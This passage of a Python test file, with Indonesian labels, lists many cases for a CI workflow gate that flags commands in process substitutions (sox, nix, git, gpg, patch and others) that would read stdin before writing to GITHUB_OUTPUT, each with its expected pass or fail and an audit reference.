    skenario_substitusi(tmp, 'sub3209c',
                        '> >(vagrant --provider ssh; cat >> "$GITHUB_OUTPUT")',
                        'vagrant --provider ssh: ssh adalah subcommand: gerbang gagal (Audit 3209)', False)

    skenario_substitusi(tmp, 'sub3209d',
                        '> >(vagrant --provider virtualbox up; cat >> "$GITHUB_OUTPUT")',
                        'vagrant --provider pisah up bukan sesi ssh: gerbang lolos (Audit 3209)', True)

    skenario_substitusi(tmp, 'sub1139',
                        '> >(docker build -f- .; cat >> "$GITHUB_OUTPUT")',
                        'bentuk merekat -f- docker build: gerbang gagal (Audit 2021)', False)

    skenario_substitusi(tmp, 'sub1144',
                        '> >(buildah bud --label --stdin .; cat >> "$GITHUB_OUTPUT")',
                        '--stdin sebagai nilai --label buildah: gerbang lolos (Audit 2027)', True)

    skenario_substitusi(tmp, 'sub1145',
                        '> >(ffmpeg -i berkas.mp4 out.mp4; cat >> "$GITHUB_OUTPUT")',
                        'interaksi stdin ffmpeg bawaan aktif: gerbang gagal (Audit 2033)', False)

    skenario_substitusi(tmp, 'sub1146',
                        '> >(ffmpeg -nostdin -i berkas.mp4 out.mp4; cat >> "$GITHUB_OUTPUT")',
                        '-nostdin ffmpeg menekan interaksi: gerbang lolos (Audit 2033)', True)

    skenario_substitusi(tmp, 'sub1147',
                        '> >(mpv -; cat >> "$GITHUB_OUTPUT")',
                        "mpv '-' membaca media dari stdin: gerbang gagal (Audit 2034)", False)

    skenario_substitusi(tmp, 'sub1148',
                        '> >(sox - out.wav; cat >> "$GITHUB_OUTPUT")',
                        "sox '-' masukan adalah stdin: gerbang gagal (Audit 2035)", False)

    skenario_substitusi(tmp, 'sub3210',
                        '> >(sox --comment x - out.wav; cat >> "$GITHUB_OUTPUT")',
                        'sox --comment bernilai: stdin masukan: gerbang gagal (Audit 3210)', False)

    skenario_substitusi(tmp, 'sub3210b',
                        '> >(sox --add-comment x - out.wav; cat >> "$GITHUB_OUTPUT")',
                        'sox --add-comment bernilai: stdin masukan: gerbang gagal (Audit 3210)', False)

    skenario_substitusi(tmp, 'sub3210c',
                        '> >(sox --comment-file f.txt - out.wav; cat >> "$GITHUB_OUTPUT")',
                        'sox --comment-file bernilai: stdin masukan: gerbang gagal (Audit 3210)', False)

    skenario_substitusi(tmp, 'sub3210d',
                        '> >(sox --replay-gain track - out.wav; cat >> "$GITHUB_OUTPUT")',
                        'sox --replay-gain bernilai: stdin masukan: gerbang gagal (Audit 3210)', False)

    skenario_substitusi(tmp, 'sub3210e',
                        '> >(sox --temp /tmp - out.wav; cat >> "$GITHUB_OUTPUT")',
                        'sox --temp bernilai: stdin masukan: gerbang gagal (Audit 3210)', False)

    skenario_substitusi(tmp, 'sub3210f',
                        '> >(sox --combine mix - out.wav; cat >> "$GITHUB_OUTPUT")',
                        'sox --combine bernilai: stdin masukan: gerbang gagal (Audit 3210)', False)

    skenario_substitusi(tmp, 'sub3210g',
                        '> >(sox --endian little - out.wav; cat >> "$GITHUB_OUTPUT")',
                        'sox --endian bernilai: stdin masukan: gerbang gagal (Audit 3210)', False)

    skenario_substitusi(tmp, 'sub3210h',
                        '> >(sox --plot octave - out.wav; cat >> "$GITHUB_OUTPUT")',
                        'sox --plot bernilai: stdin masukan: gerbang gagal (Audit 3210)', False)

    skenario_substitusi(tmp, 'sub3210i',
                        '> >(sox --output out.wav - out.wav; cat >> "$GITHUB_OUTPUT")',
                        'sox --output bernilai: stdin masukan: gerbang gagal (Audit 3210)', False)

    skenario_substitusi(tmp, 'sub3210j',
                        '> >(sox --effects-file e.txt --play-rate-arg 44100 --dft-min 10 -C 5 - out.wav; cat >> "$GITHUB_OUTPUT")',
                        'sox --effects-file/--play-rate-arg/--dft-min/-C bernilai: stdin masukan: gerbang gagal (Audit 3210)', False)

    skenario_substitusi(tmp, 'sub3210k',
                        '> >(sox --help-effect tremolo - out.wav; cat >> "$GITHUB_OUTPUT")',
                        'sox --help-effect keluar sebelum stdin: gerbang lolos (Audit 3210)', True)

    skenario_substitusi(tmp, 'sub3210l',
                        '> >(sox --comment x in.wav out.wav; cat >> "$GITHUB_OUTPUT")',
                        'sox --comment bernilai tapi masukan berkas: gerbang lolos (Audit 3210)', True)

    skenario_substitusi(tmp, 'sub1149',
                        '> >(tesseract - stdout; cat >> "$GITHUB_OUTPUT")',
                        "tesseract '-' masukan adalah stdin: gerbang gagal (Audit 2036)", False)

    skenario_substitusi(tmp, 'sub3211',
                        '> >(tesseract --loglevel ALL stdin out; cat >> "$GITHUB_OUTPUT")',
                        'tesseract --loglevel bernilai: stdin masukan: gerbang gagal (Audit 3211)', False)

    skenario_substitusi(tmp, 'sub3211b',
                        '> >(tesseract --loglevel ALL - out; cat >> "$GITHUB_OUTPUT")',
                        "tesseract --loglevel bernilai: '-' masukan: gerbang gagal (Audit 3211)", False)

    skenario_substitusi(tmp, 'sub3211c',
                        '> >(tesseract --loglevel ALL img.png out; cat >> "$GITHUB_OUTPUT")',
                        'tesseract --loglevel bernilai tapi masukan berkas: gerbang lolos (Audit 3211)', True)

    skenario_substitusi(tmp, 'sub3211d',
                        '> >(tesseract --lstm-choice-mode 2 stdin out; cat >> "$GITHUB_OUTPUT")',
                        'tesseract --lstm-choice-mode bukan opsi (jadi nama berkas): gerbang lolos (Audit 3211)', True)

    skenario_substitusi(tmp, 'sub3211e',
                        '> >(tesseract --print-parameters-to-file params.txt stdin out; cat >> "$GITHUB_OUTPUT")',
                        'tesseract --print-parameters-to-file bukan opsi (jadi nama berkas): gerbang lolos (Audit 3211)', True)

    skenario_substitusi(tmp, 'sub3211f',
                        '> >(tesseract -c lstm_choice_mode=2 stdin out; cat >> "$GITHUB_OUTPUT")',
                        'tesseract -c lstm_choice_mode cara benar: stdin masukan: gerbang gagal (Audit 3211)', False)

    skenario_substitusi(tmp, 'sub1150',
                        '> >(guix repl; cat >> "$GITHUB_OUTPUT")',
                        'guix repl membaca stdin: gerbang gagal (Audit 2037)', False)

    skenario_substitusi(tmp, 'sub1151',
                        '> >(nix eval --arg-from-stdin x; cat >> "$GITHUB_OUTPUT")',
                        '--arg-from-stdin nix meneruskan stdin: gerbang gagal (Audit 2038)', False)

    skenario_substitusi(tmp, 'sub3217',
                        '> >(nix repl -f-; cat >> "$GITHUB_OUTPUT")',
                        'nix repl -f- merekat: ekspresi dari stdin: gerbang gagal (Audit 3217)', False)

    skenario_substitusi(tmp, 'sub3217b',
                        '> >(nix repl -f -; cat >> "$GITHUB_OUTPUT")',
                        'nix repl -f - pisah (kontrol): ekspresi dari stdin: gerbang gagal (Audit 3217)', False)

    skenario_substitusi(tmp, 'sub3217c',
                        '> >(nix eval -f-; cat >> "$GITHUB_OUTPUT")',
                        'nix eval -f- merekat: ekspresi dari stdin: gerbang gagal (Audit 3217)', False)

    skenario_substitusi(tmp, 'sub3217d',
                        '> >(nix repl -f file.nix; cat >> "$GITHUB_OUTPUT")',
                        'nix repl -f file.nix: ekspresi dari berkas: gerbang lolos (Audit 3217)', True)

    skenario_substitusi(tmp, 'sub3217e',
                        '> >(nix repl --file=-; cat >> "$GITHUB_OUTPUT")',
                        'nix repl --file=- (kontrol): ekspresi dari stdin: gerbang gagal (Audit 3217)', False)

    skenario_substitusi(tmp, 'sub3217f',
                        '> >(nix repl -f=-; cat >> "$GITHUB_OUTPUT")',
                        'nix repl -f=-: SENGAJA belum dimodelkan - issue #3254 terpisah: gerbang lolos (Audit 3217)', True)

    skenario_substitusi(tmp, 'sub3237',
                        '> >(nix-store --import; cat >> "$GITHUB_OUTPUT")',
                        'nix-store --import membaca serialisasi dari stdin: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237b',
                        '> >(nix-store --restore /tmp/x; cat >> "$GITHUB_OUTPUT")',
                        'nix-store --restore membaca arsip NAR dari stdin: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237c',
                        '> >(nix-store --serve; cat >> "$GITHUB_OUTPUT")',
                        'nix-store --serve akses store lewat stdin/stdout: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237d',
                        '> >(nix-store --load-db; cat >> "$GITHUB_OUTPUT")',
                        'nix-store --load-db membaca dump db dari stdin: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237e',
                        '> >(nix-store --export /nix/store/abc; cat >> "$GITHUB_OUTPUT")',
                        'nix-store --export menulis ke stdout (bukan stdin): gerbang lolos (Audit 3237)', True)

    skenario_substitusi(tmp, 'sub3237f',
                        '> >(nix-store --add-root --import; cat >> "$GITHUB_OUTPUT")',
                        'nix-store --add-root --import: --import tertelan jadi nilai (bukan operasi): gerbang lolos (Audit 3237)', True)

    skenario_substitusi(tmp, 'sub3237g',
                        '> >(nix-build -; cat >> "$GITHUB_OUTPUT")',
                        'nix-build -: fileish - = ekspresi dari stdin: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237h',
                        '> >(nix-build; cat >> "$GITHUB_OUTPUT")',
                        'nix-build telanjang memakai ./default.nix: gerbang lolos (Audit 3237)', True)

    skenario_substitusi(tmp, 'sub3237i',
                        '> >(nix-build -E "1+1"; cat >> "$GITHUB_OUTPUT")',
                        'nix-build -E: argumen adalah ekspresi (bukan fileish): gerbang lolos (Audit 3237)', True)

    skenario_substitusi(tmp, 'sub3237j',
                        '> >(nix-build -A foo -; cat >> "$GITHUB_OUTPUT")',
                        'nix-build -A foo -: - sesudah nilai -A adalah fileish stdin: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237k',
                        '> >(nix-build --arg x - -; cat >> "$GITHUB_OUTPUT")',
                        'nix-build --arg x - -: --arg menelan 2 token, - kedua fileish: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237l',
                        '> >(nix-build --arg-from-stdin x; cat >> "$GITHUB_OUTPUT")',
                        'nix-build --arg-from-stdin: isi stdin jadi nilai argumen: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237m',
                        '> >(nix-instantiate -; cat >> "$GITHUB_OUTPUT")',
                        'nix-instantiate -: fileish - = ekspresi dari stdin: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237n',
                        '> >(nix-instantiate --eval -; cat >> "$GITHUB_OUTPUT")',
                        'nix-instantiate --eval -: --eval tak mengubah makna fileish: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237o',
                        '> >(nix-instantiate --find-file -; cat >> "$GITHUB_OUTPUT")',
                        'nix-instantiate --find-file -: - adalah nama yang dicari (bukan stdin): gerbang lolos (Audit 3237)', True)

    skenario_substitusi(tmp, 'sub3237p',
                        '> >(nix-shell -; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell -: path - = ekspresi dari stdin: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237q',
                        '> >(nix-shell -p hello; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell -p hello: paket dari nixpkgs, tanpa fileish: gerbang lolos (Audit 3237)', True)

    skenario_substitusi(tmp, 'sub3237r',
                        '> >(nix-shell --arg-from-stdin x; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell --arg-from-stdin: isi stdin jadi nilai argumen: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237s',
                        '> >(nix-env -i hello; cat >> "$GITHUB_OUTPUT")',
                        'nix-env -i hello: pasang paket, tanpa -f: gerbang lolos (Audit 3237)', True)

    skenario_substitusi(tmp, 'sub3237t',
                        '> >(nix-env -f - -iA hello; cat >> "$GITHUB_OUTPUT")',
                        'nix-env -f -: fileish - = ekspresi dari stdin: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237u',
                        '> >(nix-env --file=- -iA hello; cat >> "$GITHUB_OUTPUT")',
                        'nix-env --file=-: bentuk = nilai - = stdin: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237v',
                        '> >(nix-env -f file.nix -iA hello; cat >> "$GITHUB_OUTPUT")',
                        'nix-env -f file.nix: ekspresi dari berkas: gerbang lolos (Audit 3237)', True)

    skenario_substitusi(tmp, 'sub3237w',
                        '> >(nix-env --arg-from-stdin x -i hello; cat >> "$GITHUB_OUTPUT")',
                        'nix-env --arg-from-stdin: isi stdin jadi nilai argumen: gerbang gagal (Audit 3237)', False)

    skenario_substitusi(tmp, 'sub3237x',
                        '> >(nix-build --arg x --arg-from-stdin; cat >> "$GITHUB_OUTPUT")',
                        'nix-build --arg x --arg-from-stdin: tertelan jadi nilai --arg (bukan opsi): gerbang lolos (Audit 3237)', True)

    skenario_substitusi(tmp, 'sub3237y',
                        '> >(nix-shell --command cat; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell --command cat: perintah dalam string membaca stdin: gerbang gagal (Audit 3237 R1)', False)

    skenario_substitusi(tmp, 'sub3237z',
                        '> >(nix-shell --command "echo hi"; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell --command echo: perintah dalam string tak menguras: gerbang lolos (Audit 3237 R1)', True)

    skenario_substitusi(tmp, 'sub3237za',
                        '> >(nix-shell --run cat; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell --run cat: perintah dalam string membaca stdin: gerbang gagal (Audit 3237 R1)', False)

    skenario_substitusi(tmp, 'sub3237zb',
                        '> >(nix-shell --command=cat; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell --command=cat: bentuk = ikut dinilai: gerbang gagal (Audit 3237 R1)', False)

    skenario_substitusi(tmp, 'sub3237zc',
                        '> >(nix-shell --command "cat | head"; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell --command cat | head: pipa dalam string ikut dinilai: gerbang gagal (Audit 3237 R1)', False)

    skenario_substitusi(tmp, 'sub3237zd',
                        '> >(nix-shell --command "echo hi; cat"; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell --command echo; cat: segmen kedua menguras: gerbang gagal (Audit 3237 R1)', False)

    skenario_substitusi(tmp, 'sub3237ze',
                        '> >(nix-shell -p hello --command cat; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell -p hello --command cat: perintah sesudah paket tetap dinilai: gerbang gagal (Audit 3237 R1)', False)

    skenario_substitusi(tmp, 'sub3237zf',
                        '> >(nix-shell --command; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell --command menggantung: galat tanpa jalan: gerbang lolos (Audit 3237 R1)', True)

    skenario_substitusi(tmp, 'sub3237zg',
                        '> >(nix-build --arg-from-file x -; cat >> "$GITHUB_OUTPUT")',
                        'nix-build --arg-from-file x -: - adalah nama berkas literal (bukan stdin): gerbang lolos (Audit 3237 R2)', True)

    skenario_substitusi(tmp, 'sub3237zh',
                        '> >(nix-build --arg-from-file=x -; cat >> "$GITHUB_OUTPUT")',
                        'nix-build --arg-from-file=x -: bentuk = menelan nilai kedua juga: gerbang lolos (Audit 3237 R2)', True)

    skenario_substitusi(tmp, 'sub3237zi',
                        '> >(nix-instantiate --arg-from-file x -; cat >> "$GITHUB_OUTPUT")',
                        'nix-instantiate --arg-from-file x -: - adalah nama berkas literal: gerbang lolos (Audit 3237 R2)', True)

    skenario_substitusi(tmp, 'sub3237zj',
                        '> >(nix-instantiate --arg-from-file=x -; cat >> "$GITHUB_OUTPUT")',
                        'nix-instantiate --arg-from-file=x -: bentuk = menelan nilai kedua juga: gerbang lolos (Audit 3237 R2)', True)

    skenario_substitusi(tmp, 'sub3237zk',
                        '> >(nix-shell --arg-from-file x -; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell --arg-from-file x -: - adalah nama berkas literal: gerbang lolos (Audit 3237 R2)', True)

    skenario_substitusi(tmp, 'sub3237zl',
                        '> >(nix-shell --arg-from-file=x -; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell --arg-from-file=x -: bentuk = menelan nilai kedua juga: gerbang lolos (Audit 3237 R2)', True)

    skenario_substitusi(tmp, 'sub3237zm',
                        '> >(nix-env --arg-from-file x -; cat >> "$GITHUB_OUTPUT")',
                        'nix-env --arg-from-file x -: - adalah nama berkas literal: gerbang lolos (Audit 3237 R2)', True)

    skenario_substitusi(tmp, 'sub3237zn',
                        '> >(nix-env --arg-from-file=x -; cat >> "$GITHUB_OUTPUT")',
                        'nix-env --arg-from-file=x -: bentuk = menelan nilai kedua juga: gerbang lolos (Audit 3237 R2)', True)

    skenario_substitusi(tmp, 'sub3237zo',
                        '> >(nix-build --arg=x -; cat >> "$GITHUB_OUTPUT")',
                        'nix-build --arg=x -: mekanisme sama untuk --arg bentuk =: gerbang lolos (Audit 3237 R2)', True)

    skenario_substitusi(tmp, 'sub3237zp',
                        '> >(nix-build --arg-from-file=x foo.nix -; cat >> "$GITHUB_OUTPUT")',
                        'nix-build --arg-from-file=x foo.nix -: fileish sesudah nilai tetap menguras: gerbang gagal (Audit 3237 R2)', False)

    skenario_substitusi(tmp, 'sub3237zq',
                        '> >(nix-build -vj -; cat >> "$GITHUB_OUTPUT")',
                        'nix-build -vj -: - adalah nilai -j di ujung bundel (bukan fileish): gerbang lolos (Audit 3237 R3)', True)

    skenario_substitusi(tmp, 'sub3237zr',
                        '> >(nix-build -vj 4; cat >> "$GITHUB_OUTPUT")',
                        'nix-build -vj 4: tanpa fileish dipakai ./default.nix: gerbang lolos (Audit 3237 R3)', True)

    skenario_substitusi(tmp, 'sub3237zs',
                        '> >(nix-build -j -; cat >> "$GITHUB_OUTPUT")',
                        'nix-build -j -: kontrol -j tunggal menelan -: gerbang lolos (Audit 3237 R3)', True)

    skenario_substitusi(tmp, 'sub3237zt',
                        '> >(nix-build -vj 4 -; cat >> "$GITHUB_OUTPUT")',
                        'nix-build -vj 4 -: fileish sesudah bundel tetap menguras: gerbang gagal (Audit 3237 R3)', False)

    skenario_substitusi(tmp, 'sub3237zu',
                        '> >(nix-build -vE -; cat >> "$GITHUB_OUTPUT")',
                        'nix-build -vE -: -E di tengah bundel menyalakan mode ekspresi: gerbang lolos (Audit 3237 R3)', True)

    skenario_substitusi(tmp, 'sub3237zv',
                        '> >(nix-build -j4 -; cat >> "$GITHUB_OUTPUT")',
                        'nix-build -j4 -: nilai merekat -j4 lalu fileish -: gerbang gagal (Audit 3237 R3)', False)

    skenario_substitusi(tmp, 'sub3237zw',
                        '> >(nix-shell -vp hello -; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell -vp hello -: mode -p tak punya fileish, - adalah nama paket (nix-build.in: @exprs diganti bila $packages): gerbang lolos (Audit 3237 R3)', True)

    skenario_substitusi(tmp, 'sub3237zza',
                        '> >(nix-shell --packages hello -; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell --packages hello -: bentuk panjang sama, - adalah nama paket: gerbang lolos (Audit 3237 R3)', True)

    skenario_substitusi(tmp, 'sub3237zx',
                        '> >(nix-shell -pv hello; cat >> "$GITHUB_OUTPUT")',
                        'nix-shell -pv hello: -p di tengah bundel, sisa bundel nama paket: gerbang lolos (Audit 3237 R3)', True)

    skenario_substitusi(tmp, 'sub3237zy',
                        '> >(nix-env -fj - -i hello; cat >> "$GITHUB_OUTPUT")',
                        'nix-env -fj -: -f di tengah bundel menelan j sebagai nilai, - sesudahnya pola paket: gerbang lolos (Audit 3237 R3)', True)

    skenario_substitusi(tmp, 'sub3237zz',
                        '> >(nix-env -vf - -i hello; cat >> "$GITHUB_OUTPUT")',
                        'nix-env -vf -: -f di ujung bundel menelan - sebagai nilai fileish: gerbang gagal (Audit 3237 R3)', False)

    skenario_substitusi(tmp, 'sub3237zzb',
                        '> >(nix-env -f-; cat >> "$GITHUB_OUTPUT")',
                        'nix-env -f-: bentuk merekat pendek, nilai - = ekspresi dari stdin: gerbang gagal (Audit 3237 R4)', False)

    skenario_substitusi(tmp, 'sub3237zzc',
                        '> >(nix-env -f- -i hello; cat >> "$GITHUB_OUTPUT")',
                        'nix-env -f- -i hello: bentuk merekat dalam perintah nyata: gerbang gagal (Audit 3237 R4)', False)

    skenario_substitusi(tmp, 'sub3240',
                        '> >(git apply -p 1; cat >> "$GITHUB_OUTPUT")',
                        'git apply -p 1: nilai strip bukan berkas patch, patch dari stdin: gerbang gagal (Audit 3240)', False)

    skenario_substitusi(tmp, 'sub3240b',
                        '> >(git apply --strip 1; cat >> "$GITHUB_OUTPUT")',
                        'git apply --strip 1: sama bentuk panjang: gerbang gagal (Audit 3240)', False)

    skenario_substitusi(tmp, 'sub3240c',
                        '> >(git apply -p1; cat >> "$GITHUB_OUTPUT")',
                        'git apply -p1: kontrol bentuk merekat tetap menguras: gerbang gagal (Audit 3240)', False)

    skenario_substitusi(tmp, 'sub3240d',
                        '> >(git apply --strip=1; cat >> "$GITHUB_OUTPUT")',
                        'git apply --strip=1: kontrol bentuk = tetap menguras: gerbang gagal (Audit 3240)', False)

    skenario_substitusi(tmp, 'sub3240e',
                        '> >(git apply file.patch; cat >> "$GITHUB_OUTPUT")',
                        'git apply file.patch: kontrol berkas patch nyata: gerbang lolos (Audit 3240)', True)

    skenario_substitusi(tmp, 'sub3240f',
                        '> >(git apply -vp 1; cat >> "$GITHUB_OUTPUT")',
                        'git apply -vp 1: bundel -p di ujung menelan 1: gerbang gagal (Audit 3240)', False)

    skenario_substitusi(tmp, 'sub3240g',
                        '> >(git apply -C dir -p 1; cat >> "$GITHUB_OUTPUT")',
                        'git apply -C dir -p 1: dua opsi bernilai lalu tanpa berkas: gerbang gagal (Audit 3240)', False)

    skenario_substitusi(tmp, 'sub3240h',
                        '> >(git apply -p; cat >> "$GITHUB_OUTPUT")',
                        'git apply -p menggantung: galat tanpa jalan: gerbang lolos (Audit 3240)', True)

    skenario_substitusi(tmp, 'sub3241',
                        '> >(git log --author --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git log --author --stdin: --stdin ditelan pola penulis: gerbang lolos (Audit 3241)', True)

    skenario_substitusi(tmp, 'sub3241b',
                        '> >(git log --format --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git log --format --stdin: galat tanpa jalan: gerbang lolos (Audit 3241)', True)

    skenario_substitusi(tmp, 'sub3241c',
                        '> >(git log --diff-filter --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git log --diff-filter --stdin: --stdin ditelan penyaring: gerbang lolos (Audit 3241)', True)

    skenario_substitusi(tmp, 'sub3241d',
                        '> >(git log --source --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git log --source --stdin: --source bendera, stdin dibaca: gerbang gagal (Audit 3241)', False)

    skenario_substitusi(tmp, 'sub3241e',
                        '> >(git log --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git log --stdin: kontrol bendera telanjang: gerbang gagal (Audit 3241)', False)

    skenario_substitusi(tmp, 'sub3241f',
                        '> >(git log --author x --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git log --author x --stdin: nilai terisi lalu bendera: gerbang gagal (Audit 3241)', False)

    skenario_substitusi(tmp, 'sub3241g',
                        '> >(git log -- --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git log -- --stdin: --stdin sesudah -- adalah revisi: gerbang lolos (Audit 3241)', True)

    skenario_substitusi(tmp, 'sub3241h',
                        '> >(git rev-list --author --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git rev-list --author --stdin: sama di rev-list: gerbang lolos (Audit 3241)', True)

    skenario_substitusi(tmp, 'sub3241i',
                        '> >(git rev-list --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git rev-list --stdin: kontrol bendera telanjang: gerbang gagal (Audit 3241)', False)

    skenario_substitusi(tmp, 'sub3241j',
                        '> >(git name-rev --refs --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git name-rev --refs --stdin: --stdin ditelan pola refs: gerbang lolos (Audit 3241)', True)

    skenario_substitusi(tmp, 'sub3241k',
                        '> >(git name-rev --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git name-rev --stdin: kontrol bendera telanjang: gerbang gagal (Audit 3241)', False)

    skenario_substitusi(tmp, 'sub3241l',
                        '> >(git check-attr --source --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git check-attr --source --stdin: --stdin ditelan sumber: gerbang lolos (Audit 3241)', True)

    skenario_substitusi(tmp, 'sub3241m',
                        '> >(git diff-tree --diff-filter --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git diff-tree --diff-filter --stdin: --stdin ditelan penyaring: gerbang lolos (Audit 3241)', True)

    skenario_substitusi(tmp, 'sub3241n',
                        '> >(git update-ref -m --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git update-ref -m --stdin: --stdin ditelan alasan: gerbang lolos (Audit 3241)', True)

    skenario_substitusi(tmp, 'sub3241o',
                        '> >(git update-ref -m msg --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git update-ref -m msg --stdin: nilai terisi lalu bendera: gerbang gagal (Audit 3241)', False)

    skenario_substitusi(tmp, 'sub3241p',
                        '> >(git log --pretty --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git log --pretty --stdin: --pretty bendera, stdin dibaca: gerbang gagal (Audit 3241)', False)

    skenario_substitusi(tmp, 'sub3241q',
                        '> >(git log --max-count=1 --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git log --max-count=1 --stdin: bentuk = tak menelan: gerbang gagal (Audit 3241)', False)

    skenario_substitusi(tmp, 'sub3242',
                        '> >(gpg --batch -se -r tidakada123; cat >> "$GITHUB_OUTPUT")',
                        'gpg -se -r tidakada123: bundel sign+encrypt membaca stdin: gerbang gagal (Audit 3242)', False)

    skenario_substitusi(tmp, 'sub3242b',
                        '> >(gpg --batch -es -r tidakada123; cat >> "$GITHUB_OUTPUT")',
                        'gpg -es -r tidakada123: bundel urutan terbalik sama: gerbang gagal (Audit 3242)', False)

    skenario_substitusi(tmp, 'sub3242c',
                        '> >(gpg --batch -ae -r tidakada123; cat >> "$GITHUB_OUTPUT")',
                        'gpg -ae -r tidakada123: armor+encrypt membaca stdin: gerbang gagal (Audit 3242)', False)

    skenario_substitusi(tmp, 'sub3242d',
                        '> >(gpg --batch -b -r tidakada123; cat >> "$GITHUB_OUTPUT")',
                        'gpg -b -r tidakada123: -b detach-sign membaca stdin: gerbang gagal (Audit 3242)', False)

    skenario_substitusi(tmp, 'sub3242e',
                        '> >(gpg --batch -s -r tidakada123; cat >> "$GITHUB_OUTPUT")',
                        'gpg -s -r tidakada123: kontrol token persis tetap menguras: gerbang gagal (Audit 3242)', False)

    skenario_substitusi(tmp, 'sub3242f',
                        '> >(gpg --batch -ez 9 -r tidakada123; cat >> "$GITHUB_OUTPUT")',
                        'gpg -ez 9 -r tidakada123: bundel e lalu -z bernilai 9: gerbang gagal (Audit 3242)', False)

    skenario_substitusi(tmp, 'sub3242g',
                        '> >(gpg --batch -ez -r tidakada123; cat >> "$GITHUB_OUTPUT")',
                        'gpg -ez -r tidakada123: -z menelan -r, tanpa penerima: gerbang lolos (Audit 3242)', True)

    skenario_substitusi(tmp, 'sub3242h',
                        '> >(gpg --batch -ze -r tidakada123; cat >> "$GITHUB_OUTPUT")',
                        'gpg -ze -r tidakada123: -z menelan e, tanpa modus = mode tebak membaca stdin: gerbang gagal (Audit 3286; dulu lolos per Audit 3242)', False)

    skenario_substitusi(tmp, 'sub3242i',
                        '> >(gpg --batch -re -r tidakada123; cat >> "$GITHUB_OUTPUT")',
                        'gpg -re -r tidakada123: -r menelan e, tanpa modus = mode tebak membaca stdin: gerbang gagal (Audit 3286; dulu lolos per Audit 3242)', False)

    skenario_substitusi(tmp, 'sub3242j',
                        '> >(gpg --batch -se file.txt; cat >> "$GITHUB_OUTPUT")',
                        'gpg -se file.txt: kontrol berkas operand: gerbang lolos (Audit 3242)', True)

    skenario_substitusi(tmp, 'sub3242k',
                        '> >(gpg --batch -se -; cat >> "$GITHUB_OUTPUT")',
                        'gpg -se -: operand - adalah stdin: gerbang gagal (Audit 3242)', False)

    skenario_substitusi(tmp, 'sub3243',
                        '> >(patch -D FOO f.txt; cat >> "$GITHUB_OUTPUT")',
                        'patch -D FOO f.txt: nilai ifdef bukan berkas patch: gerbang gagal (Audit 3243)', False)

    skenario_substitusi(tmp, 'sub3243b',
                        '> >(patch --version-control numbered f.txt; cat >> "$GITHUB_OUTPUT")',
                        'patch --version-control numbered f.txt: nilai metode bukan berkas: gerbang gagal (Audit 3243)', False)

    skenario_substitusi(tmp, 'sub3243c',
                        '> >(patch --reject-format unified f.txt; cat >> "$GITHUB_OUTPUT")',
                        'patch --reject-format unified f.txt: nilai format bukan berkas: gerbang gagal (Audit 3243)', False)

    skenario_substitusi(tmp, 'sub3243d',
                        '> >(patch -g 1 f.txt; cat >> "$GITHUB_OUTPUT")',
                        'patch -g 1 f.txt: nilai get bukan berkas patch: gerbang gagal (Audit 3243)', False)

    skenario_substitusi(tmp, 'sub3243e',
                        '> >(patch -D FOO f.txt p.diff; cat >> "$GITHUB_OUTPUT")',
                        'patch -D FOO f.txt p.diff: kontrol berkas patch diberi: gerbang lolos (Audit 3243)', True)

    skenario_substitusi(tmp, 'sub3243f',
                        '> >(patch -V numbered f.txt; cat >> "$GITHUB_OUTPUT")',
                        'patch -V numbered f.txt: bentuk pendek version-control: gerbang gagal (Audit 3243)', False)

    skenario_substitusi(tmp, 'sub3243g',
                        '> >(patch -z .bak f.txt; cat >> "$GITHUB_OUTPUT")',
                        'patch -z .bak f.txt: nilai suffix bukan berkas patch: gerbang gagal (Audit 3243)', False)

    skenario_substitusi(tmp, 'sub3243h',
                        '> >(patch --read-only ignore f.txt; cat >> "$GITHUB_OUTPUT")',
                        'patch --read-only ignore f.txt: nilai perilaku bukan berkas: gerbang gagal (Audit 3243)', False)

    skenario_substitusi(tmp, 'sub3243i',
                        '> >(patch -Z f.txt p.diff; cat >> "$GITHUB_OUTPUT")',
